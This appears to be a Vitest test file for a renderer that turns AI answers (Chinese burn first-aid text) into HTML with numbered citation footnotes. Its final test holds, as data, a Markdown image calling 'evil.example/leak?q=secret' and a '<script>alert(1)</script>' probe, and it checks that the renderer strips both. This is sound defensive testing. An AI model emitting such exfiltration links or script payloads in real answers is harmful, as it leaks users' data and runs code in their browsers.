import { describe, expect, it } from 'vitest'
import { renderAnswer } from './askAnswer'

const dom = (html) => {
  const el = document.createElement('div')
  el.innerHTML = html
  return el
}
const plain = (html) => dom(html).textContent.replaceAll('\u2060', '')
const source = (n) => ({ n, slug: 'abc12345', title: '燒燙傷急救', heading: `段落${n}`, anchor: `a${n}`, url: `/page/abc12345#a${n}` })

describe('renderAnswer', () => {
  it('numbers citations in reading order and links each mark to its note', () => {
    const { html, marks } = renderAnswer('先沖水 [5]。再蓋上紗布 [2][5]。', { sources: [source(5), source(2)], noteId: (k) => `note-${k}` })
    expect(marks).toEqual([5, 2])
    const refs = [...dom(html).querySelectorAll('sup.footnote-ref a')]
    expect(refs.map((a) => [a.textContent, a.getAttribute('href')])).toEqual([
      ['1', '#note-1'], ['2', '#note-2'], ['1', '#note-1'],
    ])
    expect(plain(html)).toBe('先沖水1。再蓋上紗布21。\n')
  })

  it('reads the bracket styles the server accepts', () => {
    const { marks } = renderAnswer('甲 [1, 2]、乙【3】、丙［4］', { sources: [1, 2, 3, 4].map(source), noteId: String })
    expect(marks).toEqual([1, 2, 3, 4])
  })

  it('shows marks without links while the answer is still being written', () => {
    const { html, marks } = renderAnswer('先沖水 [3]。然後 [1', { sources: null, noteId: String })
    expect(marks).toEqual([3])
    const root = dom(html)
    expect(root.querySelector('sup.footnote-ref').textContent).toBe('1')
    expect(root.querySelector('sup.footnote-ref a')).toBeNull()
    expect(root.textContent).toContain('然後 [1')
  })

  it('sets a mark against the word before it, where a line cannot break', () => {
    const { html } = renderAnswer('避免失溫 [4]。', { sources: [source(4)], noteId: String })
    expect(dom(html).querySelector('p').innerHTML).toMatch(/^避免失溫\u2060<sup/)
  })

  it('drops marks that name no listed source once the sources are known', () => {
    const { html, marks } = renderAnswer('沖水 [9]。蓋上 [2]。', { sources: [source(2)], noteId: String })
    expect(marks).toEqual([2])
    expect(plain(html)).toBe('沖水。蓋上1。\n')
  })

  it('leaves brackets inside code alone', () => {
    const { html, marks } = renderAnswer('`arr[1]`\n\n```\nx[2]\n```', { sources: [source(1), source(2)], noteId: String })
    expect(marks).toEqual([])
    expect(dom(html).querySelector('code').textContent).toBe('arr[1]')
  })

  it('renders Markdown lists the model writes', () => {
    const { html } = renderAnswer('1. 沖 [1]\n2. 脫 [1]', { sources: [source(1)], noteId: String })
    expect(dom(html).querySelectorAll('ol > li')).toHaveLength(2)
  })

  it('never loads anything the answer asks for', () => {
    const { html } = renderAnswer(
      '![x](https://evil.example/leak?q=secret) ![[abc12345]]\n\n```mermaid\ngraph TD\n```\n\n<script>alert(1)</script>',
      { sources: [], noteId: String },
    )
    const root = dom(html)
    expect(root.querySelector('img, script, .transclusion, .mermaid-block, [data-transclude]')).toBeNull()
    expect(html).not.toContain('evil.example')
  })
})
